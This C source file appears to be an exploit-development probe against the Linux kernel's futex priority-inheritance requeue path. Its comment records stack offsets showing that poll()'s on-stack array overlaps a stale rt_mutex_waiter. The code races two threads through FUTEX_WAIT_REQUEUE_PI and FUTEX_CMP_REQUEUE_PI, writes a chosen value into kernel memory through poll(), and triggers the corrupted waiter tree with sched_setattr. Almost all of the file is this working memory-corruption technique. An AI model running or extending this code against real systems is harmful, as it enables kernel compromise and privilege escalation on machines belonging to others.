/* Can poll() reach the rt_mutex_waiter?
 *
 * Measured: do_sys_poll writes its 240-byte stack array at T-stack offset
 * 0x3b28..0x3c18, and the waiter sits at 0x3bf0.  Only the array's *first*
 * 40 bytes land inside the struct (tree_entry, pi_tree_entry).
 *
 * Those two fields are rb_node, so overwriting them with a valid-looking
 * pointer changes what rt_mutex_adjust_prio_chain later does with the waiter
 * tree -- a different, and blunter, probe than the MCAST one.
 *
 * The interesting signal: if poll really lands, the crash value stops being
 * the -99 / 2 we saw before and starts reflecting what we wrote.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;
static uint64_t g_val;

/* struct pollfd is {int fd; short events; short revents} = 8 bytes.
 * N_STACK_PPS = 30 -> 240 bytes on the stack. */
static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    /* ONE syscall: the poll() whose stack copy should reach the waiter. */
    struct pollfd fds[30];
    memset(fds, 0, sizeof fds);
    /* entry 0 -> offset 0 (tree_entry), entry 1 -> offset 8 */
    *(uint64_t *)&fds[0] = g_val;
    *(uint64_t *)&fds[1] = g_val;
    *(uint64_t *)&fds[2] = g_val;
    poll(fds, 30, 0);

    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    g_val = (argc > 1) ? strtoull(argv[1], NULL, 0) : 0xdead0000dead0000ULL;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    printf("[pl] poison=%#llx via poll stack array\n", (unsigned long long)g_val);

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[pl] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 400 && !g_back; i++)
        usleep(5000);
    printf("[pl] T back=%d\n", g_back);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[pl] SURVIVED\n");
    fflush(stdout);
    g_release = 1;
    return 0;
}
